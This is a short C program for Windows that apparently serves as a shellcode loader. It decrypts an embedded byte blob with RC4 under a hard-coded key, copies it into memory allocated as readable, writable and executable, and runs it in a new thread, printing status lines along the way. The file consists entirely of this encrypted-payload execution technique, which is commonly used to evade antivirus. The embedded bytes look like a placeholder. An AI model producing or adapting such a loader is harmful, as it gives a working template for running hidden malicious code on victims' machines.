#include <windows.h>
#include <stdio.h>
#include <string.h>

void rc4_decrypt(unsigned char *data, int data_len, unsigned char *key, int key_len) {
    unsigned char s[256];
    int j = 0;

    for (int i = 0; i < 256; i++)
        s[i] = i;

    for (int i = 0; i < 256; i++) {
        j = (j + s[i] + key[i % key_len]) % 256;
        unsigned char tmp = s[i];
        s[i] = s[j];
        s[j] = tmp;
    }

    int i = 0;
    j = 0;
    for (int n = 0; n < data_len; n++) {
        i = (i + 1) % 256;
        j = (j + s[i]) % 256;
        unsigned char tmp = s[i];
        s[i] = s[j];
        s[j] = tmp;
        data[n] ^= s[(s[i] + s[j]) % 256];
    }
}

int main() {
    unsigned char key[] = "mysecretkey";
    int key_len = strlen((char *)key);

    unsigned char shellcode[] = "\x7a\x43\xe8\x28\x50\xd9\xae\x00\x0c\x4c\x7c\x7e\xbe\x81";
    int shellcode_len = sizeof(shellcode) - 1;

    printf("[*] Shellcode size: %d bytes\n", shellcode_len);

    rc4_decrypt(shellcode, shellcode_len, key, key_len);
    printf("[*] Decrypted with RC4 key: %s\n", key);

    void *exec = VirtualAlloc(NULL, shellcode_len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (exec == NULL) {
        printf("[-] VirtualAlloc failed: %lu\n", GetLastError());
        return 1;
    }
    printf("[+] Allocated RWX memory at: %p\n", exec);

    memcpy(exec, shellcode, shellcode_len);
    printf("[+] Shellcode copied, executing...\n");

    system("pause");

    HANDLE thread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)exec, NULL, 0, NULL);
    if (thread == NULL) {
        printf("[-] CreateThread failed: %lu\n", GetLastError());
        return 1;
    }

    WaitForSingleObject(thread, INFINITE);
    return 0;
}
